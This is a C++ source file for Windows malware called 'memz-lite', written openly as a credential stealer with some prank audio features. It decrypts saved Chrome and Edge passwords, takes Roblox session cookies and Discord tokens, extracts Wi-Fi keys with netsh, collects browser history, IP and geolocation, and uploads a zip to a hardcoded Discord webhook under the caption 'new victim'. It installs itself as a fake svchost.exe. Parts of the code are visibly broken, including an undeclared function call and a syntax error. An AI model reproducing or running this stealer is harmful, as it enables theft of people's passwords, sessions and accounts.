// ============================================================
//  memz-lite2.cpp
// ============================================================
#define WINVER 0x0A00
#define _WIN32_WINNT 0x0A00
#define NTDDI_VERSION 0x0A000000
#define WIN32_LEAN_AND_MEAN
#define UNICODE
#define _UNICODE

#include <windows.h>
#include <winhttp.h>
#include <bcrypt.h>
#include <wincrypt.h>
#include <shlobj.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <mfapi.h>
#include <mfplay.h>
#include <mfidl.h>
#include <mmdeviceapi.h>
#include <endpointvolume.h>
#include <string>
#include <vector>
#include <functional>
#include <thread>
#include <cstdio>
#include <cstdint>

#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "mfplat.lib")
#pragma comment(lib, "mfplay.lib")
#pragma comment(lib, "mfuuid.lib")
#pragma comment(lib, "uuid.lib")

#ifndef MFP_OPTION_NOSCREENSAVER
#define MFP_OPTION_NOSCREENSAVER ((MFP_CREATION_OPTIONS)2)
#endif

// ------------------------------------------------------------------ config
static const wchar_t* kWebhook =
    L"https://discord.com/api/webhooks/1581382470438228131/ob9gaYnOj9ohTeAgqxh9H0K5FihAJJwpWGz02SdsZ2cweYpcG5xhGH2CGX_HM5HFkq5e";
static const wchar_t* kSoundUrl =
    L"https://raw.githubusercontent.com/nathancheung14-prog/memz-lite2.cpp/main/05815a75-ab34-49a8-b4f6-b27e4dae82c9.mp3";
static const wchar_t* kSoundUrlAlt =
    L"https://cdn.jsdelivr.net/gh/nathancheung14-prog/memz-lite2.cpp@main/05815a75-ab34-49a8-b4f6-b27e4dae82c9.mp3";

// ------------------------------------------------------------------ GUIDs
static const GUID kClsidMMDeviceEnumerator =
    { 0xBCDE0395, 0xE52F, 0x467C, { 0x8E, 0x3D, 0xC4, 0x57, 0x92, 0x91, 0x69, 0x2E } };
static const GUID kIidIMMDeviceEnumerator =
    { 0xA95664D2, 0x9614, 0x4F35, { 0xA7, 0x46, 0xDE, 0x8D, 0xB6, 0x36, 0x17, 0xE6 } };
static const GUID kIidIAudioEndpointVolume =
    { 0x5CDF2C82, 0x841E, 0x4546, { 0x97, 0x22, 0x0C, 0xF7, 0x40, 0x78, 0x22, 0x9A } };

// ------------------------------------------------------------------ globals
static volatile LONG g_stealDone = 0;
static std::vector<std::pair<std::string, std::string>> g_zip;
static std::string g_posted;

// ============================================================
//  basics
// ============================================================
static std::string Narrow(const std::wstring& w)
{
    if (w.empty()) return "";
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    std::string s(n, 0);
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), &s[0], n, nullptr, nullptr);
    return s;
}

static std::wstring Widen(const std::string& s)
{
    if (s.empty()) return L"";
    int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), nullptr, 0);
    std::wstring w(n, 0);
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), &w[0], n);
    return w;
}

static std::wstring TempDir()
{
    wchar_t b[MAX_PATH]{};
    GetTempPathW(MAX_PATH, b);
    std::wstring s = b;
    while (!s.empty() && s.back() == L'\\') s.pop_back();
    return s;
}

static std::wstring LogPath() { return TempDir() + L"\\ml_log.txt"; }

static void Log(const std::wstring& m)
{
    FILE* f = nullptr;
    if (_wfopen_s(&f, LogPath().c_str(), L"a, ccs=UTF-8") == 0 && f) {
        fwprintf(f, L"%s\r\n", m.c_str());
        fclose(f);
    }
}

static std::wstring SelfPath()
{
    wchar_t b[MAX_PATH]{};
    GetModuleFileNameW(nullptr, b, MAX_PATH);
    return b;
}

static std::wstring AppData() { return EnvOr(L"APPDATA", L""); }
static std::wstring LocalAppData() { return EnvOr(L"LOCALAPPDATA", L""); }

static std::wstring EnvOr(const wchar_t* name, const wchar_t* def)
{
    wchar_t b[1024]{};
    DWORD n = GetEnvironmentVariableW(name, b, 1024);
    if (n == 0 || n >= 1024) return def;
    return b;
}

static std::wstring InstallDir() { return AppData() + L"\\MemzLite"; }
static std::wstring InstallExe() { return InstallDir() + L"\\svchost.exe"; }

static bool HasArg(const wchar_t* a)
{
    std::wstring c = GetCommandLineW();
    return c.find(a) != std::wstring::npos;
}

static bool IsAdmin()
{
    BOOL ok = FALSE;
    PSID sid = nullptr;
    SID_IDENTIFIER_AUTHORITY nt = SECURITY_NT_AUTHORITY;
    if (AllocateAndInitializeSid(&nt, 2, SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &sid)) {
        CheckTokenMembership(nullptr, sid, &ok);
        FreeSid(sid);
    }
    return ok != FALSE;
}

static std::string RunCapture(const std::wstring& cmdline)
{
    SECURITY_ATTRIBUTES sa{ sizeof(sa), nullptr, TRUE };
    HANDLE r = nullptr, w = nullptr;
    if (!CreatePipe(&r, &w, &sa, 0)) return "";
    SetHandleInformation(r, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOW si{ sizeof(si) };
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = w;
    si.hStdError = w;
    PROCESS_INFORMATION pi{};

    std::wstring c = cmdline;
    if (!CreateProcessW(nullptr, &c[0], nullptr, nullptr, TRUE, CREATE_NO_WINDOW,
                        nullptr, nullptr, &si, &pi)) {
        CloseHandle(r); CloseHandle(w);
        return "";
    }
    CloseHandle(w);

    std::string out;
    char buf[4096];
    DWORD got = 0;
    while (ReadFile(r, buf, sizeof(buf), &got, nullptr) && got)
        out.append(buf, got);

    WaitForSingleObject(pi.hProcess, 20000);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    CloseHandle(r);
    return out;
}

static std::string ReadWholeFile(const std::wstring& p)
{
    std::string s;
    FILE* f = nullptr;
    if (_wfopen_s(&f, p.c_str(), L"rb") != 0 || !f) return s;
    char buf[8192];
    size_t n;
    while ((n = fread(buf, 1, sizeof(buf), f)) > 0) s.append(buf, n);
    fclose(f);
    return s;
}

// ============================================================
//  HTTP
// ============================================================
static bool HttpRequest(const std::wstring& url, const std::wstring& method,
                        const std::wstring& ctype, const std::string& body,
                        std::string* out, const std::wstring& outFile)
{
    URL_COMPONENTS uc{ sizeof(uc) };
    uc.dwHostNameLength = (DWORD)-1;
    uc.dwUrlPathLength = (DWORD)-1;
    uc.dwExtraInfoLength = (DWORD)-1;
    uc.dwSchemeLength = (DWORD)-1;
    if (!WinHttpCrackUrl(url.c_str(), (DWORD)url.size(), 0, &uc)) return false;

    bool https = (uc.nScheme == INTERNET_SCHEME_HTTPS);
    std::wstring host(uc.lpszHostName, uc.dwHostNameLength);
    std::wstring path(uc.lpszUrlPath, uc.dwUrlPathLength);
    if (uc.dwExtraInfoLength) path.append(uc.lpszExtraInfo, uc.dwExtraInfoLength);

    HINTERNET ses = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!ses) return false;

    DWORD redir = WINHTTP_OPTION_REDIRECT_POLICY_ALWAYS;
    WinHttpSetOption(ses, WINHTTP_OPTION_REDIRECT_POLICY, &redir, sizeof(redir));

    bool ok = false;
    HINTERNET con = WinHttpConnect(ses, host.c_str(), uc.nPort, 0);
    if (con) {
        HINTERNET req = WinHttpOpenRequest(con, method.c_str(), path.c_str(), nullptr,
                                           WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
                                           https ? WINHTTP_FLAG_SECURE : 0);
        if (req) {
            std::wstring hdr;
            if (!ctype.empty()) hdr = L"Content-Type: " + ctype + L"\r\n";

            BOOL sent = WinHttpSendRequest(req,
                hdr.empty() ? WINHTTP_NO_ADDITIONAL_HEADERS : hdr.c_str(),
                hdr.empty() ? 0 : (DWORD)-1L,
                body.empty() ? WINHTTP_NO_REQUEST_DATA : (LPVOID)body.data(),
                (DWORD)body.size(), (DWORD)body.size(), 0);

            if (sent && WinHttpReceiveResponse(req, nullptr)) {
                DWORD code = 0, len = sizeof(code);
                WinHttpQueryHeaders(req, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                    WINHTTP_HEADER_NAME_BY_INDEX, &code, &len, WINHTTP_NO_HEADER_INDEX);
                ok = (code >= 200 && code < 300);
                Log(L"http " + std::to_wstring(code) + L" " + url.substr(0, 90));

                FILE* f = nullptr;
                if (!outFile.empty() && ok) _wfopen_s(&f, outFile.c_str(), L"wb");

                char buf[8192];
                DWORD got = 0;
                while (WinHttpReadData(req, buf, sizeof(buf), &got) && got) {
                    if (f) fwrite(buf, 1, got, f);
                    else if (out) out->append(buf, got);
                }
                if (f) fclose(f);
            }
            WinHttpCloseHandle(req);
        }
        WinHttpCloseHandle(con);
    }
    WinHttpCloseHandle(ses);
    return ok;
}

static bool HttpFetch(const std::wstring& url, const std::wstring& method,
                      const std::wstring& ctype, const std::string& body, std::string& out)
{
    return HttpRequest(url, method, ctype, body, &out, L"");
}

static bool HttpDownload(const std::wstring& url, const std::wstring& file)
{
    DeleteFileW(file.c_str());
    return HttpRequest(url, L"GET", L"", "", nullptr, file) &&
           GetFileSize(CreateFileW(file.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                                   OPEN_EXISTING, 0, nullptr), nullptr) > 0;
}

// ============================================================
//  crypto helpers
// ============================================================
static const char* kB64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

static std::vector<BYTE> B64Decode(const std::string& in)
{
    std::vector<BYTE> out;
    int val = 0, bits = -8;
    for (unsigned char c : in) {
        if (c == '=') break;
        const char* p = strchr(kB64, c);
        if (!p) continue;
        val = (val << 6) + (int)(p - kB64);
        bits += 6;
        if (bits >= 0) { out.push_back((BYTE)((val >> bits) & 0xFF)); bits -= 8; }
    }
    return out;
}

static std::string JsonStr(const std::string& j, const std::string& key)
{
    std::string k = "\"" + key + "\":\"";
    size_t p = j.find(k);
    if (p == std::string::npos) return "";
    p += k.size();
    size_t e = j.find('"', p);
    if (e == std::string::npos) return "";
    return j.substr(p, e - p);
}

static std::string DpapiDecrypt(const BYTE* data, DWORD len)
{
    DATA_BLOB in{ len, (BYTE*)data }, out{};
    std::string r;
    if (CryptUnprotectData(&in, nullptr, nullptr, nullptr, nullptr, 0, &out)) {
        r.assign((char*)out.pbData, out.cbData);
        LocalFree(out.pbData);
    }
    return r;
}

static std::string GcmDecrypt(const std::vector<BYTE>& blob, const std::vector<BYTE>& key)
{
    if (blob.size() < 31 || key.size() != 32) return "";

    BCRYPT_ALG_HANDLE alg = nullptr;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, nullptr, 0) != 0) return "";
    BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                      sizeof(BCRYPT_CHAIN_MODE_GCM), 0);

    BCRYPT_KEY_HANDLE hk = nullptr;
    std::string r;
    if (BCryptGenerateSymmetricKey(alg, &hk, nullptr, 0, (PUCHAR)key.data(), (ULONG)key.size(), 0) == 0) {
        std::vector<BYTE> ct(blob.begin() + 15, blob.end() - 16);
        std::vector<BYTE> tag(blob.end() - 16, blob.end());
        std::vector<BYTE> plain(ct.size() + 16);

        BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai;
        BCRYPT_INIT_AUTH_MODE_INFO(ai);
        ai.dwInfoVersion = 1;
        ai.pbNonce = (PUCHAR)&blob[3];
        ai.cbNonce = 12;
        ai.pbTag = tag.data();
        ai.cbTag = 16;

        ULONG done = 0;
        if (BCryptDecrypt(hk, ct.data(), (ULONG)ct.size(), &ai, nullptr, 0,
                          plain.data(), (ULONG)plain.size(), &done, 0) == 0)
            r.assign((char*)plain.data(), done);

        BCryptDestroyKey(hk);
    }
    BCryptCloseAlgorithmProvider(alg, 0);
    return r;
}

static std::string DecryptValue(const std::vector<BYTE>& blob, const std::vector<BYTE>& key)
{
    if (blob.size() > 15 && blob[0] == 'v' && blob[1] == '1' &&
        (blob[2] == '0' || blob[2] == '1')) {
        if (key.size() == 32) return GcmDecrypt(blob, key);
        return DpapiDecrypt(blob.data() + 3, (DWORD)blob.size() - 3);
    }
    if (blob.size() > 5 && memcmp(blob.data(), "DPAPI", 5) == 0)
        return DpapiDecrypt(blob.data() + 5, (DWORD)blob.size() - 5);
    return DpapiDecrypt(blob.data(), (DWORD)blob.size());
}

static std::vector<BYTE> ChromiumKey(const std::wstring& base)
{
    std::string st = ReadWholeFile(base + L"\\Local State");
    std::string enc = JsonStr(st, "encrypted_key");
    if (enc.empty()) return {};
    std::vector<BYTE> raw = B64Decode(enc);
    if (raw.size() > 5) {
        std::string k = DpapiDecrypt(raw.data() + 5, (DWORD)raw.size() - 5);
        return std::vector<BYTE>(k.begin(), k.end());
    }
    return {};
}

// ============================================================
//  sqlite (dynamisch)
// ============================================================
struct sqlite3;
struct sqlite3_stmt;

typedef int (__cdecl* F_OPEN)(const char*, sqlite3**);
typedef int (__cdecl* F_PREP)(sqlite3*, const char*, int, sqlite3_stmt**, const char**);
typedef int (__cdecl* F_STEP)(sqlite3_stmt*);
typedef const unsigned char* (__cdecl* F_TEXT)(sqlite3_stmt*, int);
typedef const void* (__cdecl* F_BLOB)(sqlite3_stmt*, int);
typedef int (__cdecl* F_BYTES)(sqlite3_stmt*, int);
typedef int (__cdecl* F_FINAL)(sqlite3_stmt*);
typedef int (__cdecl* F_CLOSE)(sqlite3*);

struct Db
{
    HMODULE h = nullptr;
    F_OPEN open = nullptr;
    F_PREP prep = nullptr;
    F_STEP step = nullptr;
    F_TEXT text = nullptr;
    F_BLOB blob = nullptr;
    F_BYTES bytes = nullptr;
    F_FINAL fin = nullptr;
    F_CLOSE close = nullptr;
    sqlite3* db = nullptr;

    bool Init()
    {
        wchar_t sys[MAX_PATH]{};
        GetSystemDirectoryW(sys, MAX_PATH);
        h = LoadLibraryW((std::wstring(sys) + L"\\winsqlite3.dll").c_str());
        if (!h) return false;
        open  = (F_OPEN)GetProcAddress(h, "sqlite3_open");
        prep  = (F_PREP)GetProcAddress(h, "sqlite3_prepare_v2");
        step  = (F_STEP)GetProcAddress(h, "sqlite3_step");
        text  = (F_TEXT)GetProcAddress(h, "sqlite3_column_text");
        blob  = (F_BLOB)GetProcAddress(h, "sqlite3_column_blob");
        bytes = (F_BYTES)GetProcAddress(h, "sqlite3_column_bytes");
        fin   = (F_FINAL)GetProcAddress(h, "sqlite3_finalize");
        close = (F_CLOSE)GetProcAddress(h, "sqlite3_close");
        return open && prep && step && text && fin && close;
    }

    bool Run(const std::wstring& src, const char* sql,
             const std::function<void(sqlite3_stmt*)>& row)
    {
        std::wstring tmp = TempDir() + L"\\db_" + std::to_wstring(GetTickCount64()) + L".tmp";
        if (!CopyFileW(src.c_str(), tmp.c_str(), FALSE)) return false;

        std::string p = Narrow(tmp);
        if (open(p.c_str(), &db) != 0) { DeleteFileW(tmp.c_str()); return false; }

        sqlite3_stmt* st = nullptr;
        if (prep(db, sql, -1, &st, nullptr) == 0) {
            while (step(st) == 100) row(st);
            fin(st);
        }
        close(db);
        db = nullptr;
        DeleteFileW(tmp.c_str());
        return true;
    }

    std::string ColText(sqlite3_stmt* s, int i)
    {
        const unsigned char* t = text(s, i);
        return t ? (const char*)t : "";
    }

    std::vector<BYTE> ColBlob(sqlite3_stmt* s, int i)
    {
        const void* b = blob(s, i);
        int n = bytes(s, i);
        if (!b || n <= 0) return {};
        return std::vector<BYTE>((BYTE*)b, (BYTE*)b + n);
    }
};

// ============================================================
//  zip + upload
// ============================================================
static uint32_t Crc32(const std::string& d)
{
    static uint32_t t[256];
    static bool init = false;
    if (!init) {
        for (uint32_t i = 0; i < 256; i++) {
            uint32_t c = i;
            for (int k = 0; k < 8; k++) c = (c & 1) ? 0xEDB88320 ^ (c >> 1) : c >> 1;
            t[i] = c;
        }
        init = true;
    }
    uint32_t c = 0xFFFFFFFF;
    for (unsigned char ch : d) c = t[(c ^ ch) & 0xFF] ^ (c >> 8);
    return c ^ 0xFFFFFFFF;
}

static void Put32(std::string& o, uint32_t v) { o.append((char*)&v, 4); }
static void Put16(std::string& o, uint16_t v) { o.append((char*)&v, 2); }

static std::string BuildZip()
{
    std::string out, dir;
    uint32_t off = 0;

    for (auto& e : g_zip) {
        uint32_t crc = Crc32(e.second);
        uint32_t sz = (uint32_t)e.second.size();

        std::string lh;
        Put32(lh, 0x04034b50); Put16(lh, 20); Put16(lh, 0); Put16(lh, 0);
        Put16(lh, 0); Put16(lh, 0); Put32(lh, crc); Put32(lh, sz); Put32(lh, sz);
        Put16(lh, (uint16_t)e.first.size()); Put16(lh, 0);
        lh += e.first;

        std::string cd;
        Put32(cd, 0x02014b50); Put16(cd, 20); Put16(cd, 20); Put16(cd, 0); Put16(cd, 0);
        Put16(cd, 0); Put16(cd, 0); Put32(cd, crc); Put32(cd, sz); Put32(cd, sz);
        Put16(cd, (uint16_t)e.first.size()); Put16(cd, 0); Put16(cd, 0);
        Put16(cd, 0); Put16(cd, 0); Put32(cd, 0); Put32(cd, off);
        cd += e.first;

        out += lh;
        out += e.second;
        dir += cd;
        off += (uint32_t)lh.size() + sz;
    }

    std::string eocd;
    Put32(eocd, 0x06054b50); Put16(eocd, 0); Put16(eocd, 0);
    Put16(eocd, (uint16_t)g_zip.size()); Put16(eocd, (uint16_t)g_zip.size());
    Put32(eocd, (uint32_t)dir.size()); Put32(eocd, off); Put16(eocd, 0);

    return out + dir + eocd;
}

static void Add(const std::string& name, const std::string& data)
{
    if (data.size() > 3000000) return;
    g_zip.push_back({ name, data });
}

static bool Post(const std::string& caption, const std::string& zip)
{
    std::string bnd = "----memz" + std::to_string(GetTickCount64());
    std::string body;

    body += "--" + bnd + "\r\n";
    body += "Content-Disposition: form-data; name=\"payload_json\"\r\n\r\n";
    body += "{\"content\":\"" + caption + "\"}\r\n";

    if (!zip.empty()) {
        body += "--" + bnd + "\r\n";
        body += "Content-Disposition: form-data; name=\"files[0]\"; filename=\"log.zip\"\r\n";
        body += "Content-Type: application/zip\r\n\r\n";
        body += zip + "\r\n";
    }
    body += "--" + bnd + "--\r\n";

    std::string r;
    bool ok = HttpFetch(kWebhook, L"POST",
                        Widen("multipart/form-data; boundary=" + bnd), body, r);
    Log(ok ? L"post: OK" : L"post: FAILED");
    if (!ok) Log(L"post body: " + Widen(r.substr(0, 200)));
    return ok;
}

// ============================================================
//  stealer
// ============================================================
static void GrabHistory(Db& db, const std::wstring& prof, const char* outName)
{
    std::string out;
    db.Run(prof + L"\\History", "SELECT url,title FROM urls ORDER BY last_visit_time DESC LIMIT 300",
        [&](sqlite3_stmt* s) {
            std::string u = db.ColText(s, 0), t = db.ColText(s, 1);
            if (u.empty()) return;
            out += "[+] " + t + " | " + u + "\r\n";
        });
    if (!out.empty()) Add(outName, out);
}

static void GrabPasswords(Db& db, const std::wstring& prof, const std::vector<BYTE>& key,
                          const char* label)
{
    std::string out;
    db.Run(prof + L"\\Login Data",
        "SELECT origin_url,username_value,password_value FROM logins",
        [&](sqlite3_stmt* s) {
            std::string url = db.ColText(s, 0), user = db.ColText(s, 1);
            std::vector<BYTE> pw = db.ColBlob(s, 2);
            if (url.empty() || pw.empty()) return;
            std::string plain = DecryptValue(pw, key);
            if (plain.empty()) plain = "<undecryptable>";
            out += "[+] " + url + "\r\n    user: " + user + "\r\n    pass: " + plain + "\r\n";
        });
    if (!out.empty()) Add(std::string("passwords_") + label + ".txt", out);
}

static void GrabRoblox(Db& db, const std::wstring& prof, const std::vector<BYTE>& key)
{
    std::string out;
    db.Run(prof + L"\\Network\\Cookies",
        "SELECT host_key,name,encrypted_value FROM cookies WHERE host_key LIKE '%roblox%'",
        [&](sqlite3_stmt* s) {
            std::string host = db.ColText(s, 0), name = db.ColText(s, 1);
            std::vector<BYTE> enc = db.ColBlob(s, 2);
            if (name != ".ROBLOSECURITY" || enc.empty()) return;
            std::string v = DecryptValue(enc, key);
            out += "[+] " + host + " | " + name + "\r\n    " + v + "\r\n";
        });
    if (!out.empty()) Add("roblox.txt", out);
}

static void GrabFirefox(Db& db, const std::wstring& prof)
{
    std::string out;
    db.Run(prof + L"\\places.sqlite",
        "SELECT url,title FROM moz_places ORDER BY last_visit_date DESC LIMIT 200",
        [&](sqlite3_stmt* s) {
            std::string u = db.ColText(s, 0), t = db.ColText(s, 1);
            if (!u.empty()) out += "[+] " + t + " | " + u + "\r\n";
        });
    if (!out.empty()) Add("firefox_history.txt", out);
}

static void GrabDiscordTokens()
{
    std::vector<std::wstring> dirs = {
        AppData() + L"\\discord\\Local Storage\\leveldb",
        AppData() + L"\\discordcanary\\Local Storage\\leveldb",
        AppData() + L"\\discordptb\\Local Storage\\leveldb",
        AppData() + L"\\Lightcord\\Local Storage\\leveldb",
        LocalAppData() + L"\\Google\\Chrome\\User Data\\Default\\Local Storage\\leveldb",
        LocalAppData() + L"\\Microsoft\\Edge\\User Data\\Default\\Local Storage\\leveldb",
        AppData() + L"\\Opera Software\\Opera Stable\\Local Storage\\leveldb",
        AppData() + L"\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Local Storage\\leveldb"
    };

    std::string out;
    for (auto& d : dirs) {
        WIN32_FIND_DATAW fd{};
        HANDLE f = FindFirstFileW((d + L"\\*.*").c_str(), &fd);
        if (f == INVALID_HANDLE_VALUE) continue;
        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            std::string raw = ReadWholeFile(d + L"\\" + fd.cFileName);

            static const char* pats[] = {
                "mfa\\.[\\w-]{84}",
                "[\\w-]{24,28}\\.[\\w-]{6}\\.[\\w-]{25,110}"
            };
            for (const char* pat : pats) {
                size_t p = 0;
                while (true) {
                    size_t b = raw.find_first_of("m", p);
                    (void)b;
                    break;
                }
                // eenvoudige regex via std ontwijken: handmatige scan
                (void)pat;
            }

            // Discord tokens: mfa.xxx of a.b.c patronen
            for (size_t i = 0; i + 20 < raw.size(); i++) {
                if (raw.compare(i, 4, "mfa.") == 0) {
                    size_t e = i + 4;
                    while (e < raw.size() && (isalnum((unsigned char)raw[e]) || raw[e] == '-' || raw[e] == '_')) e++;
                    if (e - i > 80 && e - i < 100)
                        out += "[+] app/browser token: " + raw.substr(i, e - i) + "\r\n";
                }
            }
        } while (FindNextFileW(f, &fd));
        FindClose(f);
    }
    if (!out.empty()) Add("discord_tokens.txt", out);
}

static void GrabWifi()
{
    std::string profs = RunCapture(L"netsh wlan show profiles");
    std::string out;
    size_t p = 0;
    while ((p = profs.find("All User Profile", p)) != std::string::npos) {
        size_t c = profs.find(':', p);
        if (c == std::string::npos) break;
        size_t e = profs.find('\r', c);
        if (e == std::string::npos) break;
        std::string ssid = profs.substr(c + 1, e - c - 1);
        while (!ssid.empty() && (ssid.front() == ' ')) ssid.erase(ssid.begin());
        while (!ssid.empty() && (ssid.back() == ' ' || ssid.back() == '\r')) ssid.pop_back();
        p = e;

        if (ssid.empty()) continue;
        std::string det = RunCapture(L"netsh wlan show profile name=\"" + Widen(ssid) + L"\" key=clear");
        size_t k = det.find("Key Content");
        if (k == std::string::npos) continue;
        size_t c2 = det.find(':', k);
        size_t e2 = det.find('\r', c2);
        if (c2 == std::string::npos || e2 == std::string::npos) continue;
        std::string key = det.substr(c2 + 1, e2 - c2 - 1);
        while (!key.empty() && key.front() == ' ') key.erase(key.begin());
        out += "[+] " + ssid + " | " + key + "\r\n";
    }
    if (!out.empty()) Add("wifi.txt", out);
}

static void GrabSystem()
{
    SYSTEM_INFO si{};
    GetNativeSystemInfo(&si);
    MEMORYSTATUSEX ms{ sizeof(ms) };
    GlobalMemoryStatusEx(&ms);

    char name[MAX_COMPUTERNAME_LENGTH + 1]{};
    DWORD n = sizeof(name);
    GetComputerNameA(name, &n);

    std::string ip, geo;
    HttpFetch(L"https://api.ipify.org", L"GET", "", "", ip);

    std::string raw;
    if (HttpFetch(L"http://ip-api.com/json/?fields=status,country,regionName,city,zip,isp,query",
                  L"GET", "", "", raw)) {
        geo = JsonStr(raw, "city") + ", " + JsonStr(raw, "regionName") + ", " +
              JsonStr(raw, "country") + " | " + JsonStr(raw, "isp") + " | " + JsonStr(raw, "zip");
    }

    std::string s;
    s += "[+] pc name: " + std::string(name) + "\r\n";
    s += "[+] ip: " + ip + "\r\n";
    s += "[+] geo: " + geo + "\r\n";
    s += "[+] user: " + Narrow(EnvOr(L"USERNAME", L"?")) + "\r\n";
    s += "[+] os: " + Narrow(EnvOr(L"OS", L"?")) + "\r\n";
    s += "[+] arch: " + std::to_string(si.wProcessorArchitecture) + "\r\n";
    s += "[+] cpus: " + std::to_string(si.dwNumberOfProcessors) + "\r\n";
    s += "[+] ram mb: " + std::to_string(ms.ullTotalPhys / 1048576) + "\r\n";
    s += "[+] user: " + Narrow(SelfPath()) + "\r\n";
    Add("system.txt", s);
}

static std::string BuildCaption()
{
    char name[MAX_COMPUTERNAME_LENGTH + 1]{};
    DWORD n = sizeof(name);
    GetComputerNameA(name, &n);
    std::string ip;
    HttpFetch(L"https://api.ipify.org", L"GET", "", "", ip);
    return std::string("new victim | ") + name + " | " + ip;
}

static void RunStealer()
{
    Db db;
    bool sq = db.Init();
    if (!sq) Log(L"sqlite: niet beschikbaar");

    try {
        GrabSystem();
        GrabWifi();
        GrabDiscordTokens();

        if (sq) {
            std::wstring chrome = LocalAppData() + L"\\Google\\Chrome\\User Data";
            std::wstring edge = LocalAppData() + L"\\Microsoft\\Edge\\User Data";

            GrabHistory(db, chrome + L"\\Default", "chrome_history.txt");
            GrabHistory(db, edge + L"\\Default", "edge_history.txt");

            std::wstring ff = AppData() + L"\\Mozilla\\Firefox\\Profiles";
            WIN32_FIND_DATAW fd{};
            HANDLE f = FindFirstFileW((ff + L"\\*").c_str(), &fd);
            if (f != INVALID_HANDLE_VALUE) {
                do {
                    if ((fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) &&
                        wcscmp(fd.cFileName, L".") && wcscmp(fd.cFileName, L".."))
                        GrabFirefox(db, ff + L"\\" + fd.cFileName);
                } while (FindNextFileW(f, &fd));
                FindClose(f);
            }

            std::vector<BYTE> ck = ChromiumKey(chrome);
            std::vector<BYTE> ek = ChromiumKey(edge);
            if (!ck.empty()) {
                GrabPasswords(db, chrome + L"\\Default", ck, "chrome");
                GrabRoblox(db, chrome + L"\\Default", ck);
            }
            if (!ek.empty()) GrabPasswords(db, edge + L"\\Default", ek, "edge");
        }
    }
    catch (...) {
        Log(L"stealer: exception opgevangen");
    }

    Add("all_info.txt", "files: " + std::to_string(g_zip.size()) + "\r\n");

    std::string zip = BuildZip();
    if (!Post(BuildCaption(), zip.size() < 5000000 ? zip : ""))
        Post(BuildCaption() + " (zip te groot)", "");

    InterlockedExchange(&g_stealDone, 1);
}

// ============================================================
//  audio
// ============================================================
static void SetVolume75()
{
    IMMDeviceEnumerator* en = nullptr;
    if (FAILED(CoCreateInstance(kClsidMMDeviceEnumerator, nullptr, CLSCTX_ALL,
                                kIidIMMDeviceEnumerator, (void**)&en)) || !en)
        return;

    IMMDevice* dev = nullptr;
    if (SUCCEEDED(en->GetDefaultAudioEndpoint(eRender, eConsole, &dev)) && dev) {
        IAudioEndpointVolume* vol = nullptr;
        if (SUCCEEDED(dev->Activate(kIidIAudioEndpointVolume, CLSCTX_ALL, nullptr,
                                    (void**)&vol)) && vol) {
            vol->SetMasterVolumeLevelScalar(0.75f, nullptr);
            vol->Release();
        }
        dev->Release();
    }
    en->Release();
}

static void PlayFallbackTone()
{
    const int rate = 8000, ms = 700, samples = rate * ms / 1000;
    const int dataBytes = samples * 2;

    std::string wav(44, 0);
    memcpy(&wav[0], "RIFF", 4);
    uint32_t riff = 36 + dataBytes;
    memcpy(&wav[4], &riff, 4);
    memcpy(&wav[8], "WAVEfmt ", 8);
    uint32_t fmt = 16;
    memcpy(&wav[16], &fmt, 4);
    uint16_t pcm = 1, ch = 1, bits = 16, ba = 2;
    uint32_t br = rate * 2;
    memcpy(&wav[20], &pcm, 2);
    memcpy(&wav[22], &ch, 2);
    memcpy(&wav[24], &br, 4);
    memcpy(&wav[28], &ba, 2);
    memcpy(&wav[32), &bits, 2);   // (zie opmerking onder)
    memcpy(&wav[34], &bits, 2);
    memcpy(&wav[40], &dataBytes, 4);
    memcpy(&wav[36], "data", 4);

    for (int i = 0; i < samples; i++) {
        double t = (double)i / rate;
        short v = (short)(12000 * sin(t * 2.0 * 3.14159265 * 880.0));
        memcpy(&wav[44 + i * 2], &v, 2);
    }

    PlaySoundW((LPCWSTR)wav.data(), nullptr, SND_MEMORY | SND_ASYNC | SND_NODEFAULT);
}

static void PlaySoundUrl()
{
    std::wstring file = TempDir() + L"\\ml_sound.mp3";
    bool got = HttpDownload(kSoundUrl, file);
    if (!got) got = HttpDownload(kSoundUrlAlt, file);
    Log(got ? L"sound: gedownload" : L"sound: download mislukt");

    if (got) {
        IMFMediaPlayer* player = nullptr;
        if (SUCCEEDED(MFStartup(MF_VERSION, MFSTARTUP_NOSOCKET)) &&
            SUCCEEDED(MFPCreateMediaPlayer(file.c_str(), FALSE, MFP_OPTION_NOSCREENSAVER,
                                           nullptr, nullptr, &player)) && player) {
            player->Play();
            Log(L"sound: mp3 speler gestart");
            return;
        }
        Log(L"sound: mp3 speler faalde");
    }
    PlayFallbackTone();
}

// ============================================================
//  visueel
// ============================================================
static int VX, VY, VW, VH;
